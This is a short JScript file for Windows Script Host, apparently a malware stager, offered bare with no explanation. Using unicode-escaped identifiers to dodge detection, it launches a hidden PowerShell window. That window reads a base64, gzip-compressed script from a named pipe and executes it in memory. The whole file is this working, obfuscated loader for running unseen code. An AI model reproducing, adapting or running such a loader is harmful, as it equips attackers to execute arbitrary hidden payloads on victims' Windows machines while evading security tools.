var host = this;
var reader = "$n='@@N@@';$p=New-Object IO.Pipes.NamedPipeServer\u0053tream($n,1,1,0);$r=New-Object IO.StreamR\u0065ader($p);$t=$r.ReadTo\u0045nd();$m=[IO.MemoryStr\u0065am]::new([Convert]::FromBase64Str\u0069ng($t));$g=[IO.Compression.GZipStr\u0065am]::new($m,[IO.Compression.CompressionMode]::Decompr\u0065ss);$s=[IO.StreamR\u0065ader]::new($g);& $executioncont\u0065xt.InvokeComm\u0061nd.NewScriptBl\u006fck($s.ReadTo\u0045nd())";
var wsh = host["WScrip\u0074"]["CreateObj\u0065ct"]("WScrip\u0074.Sh\u0065ll");
var cmd = "pow\u0065rshell.exe -NoProfil\u0065 -WindowStyl\u0065 Hidd\u0065n -Command \"" + reader.split("@@N@@").join("n1") + "\"";
wsh["R\u0075n"](cmd, 0, false);
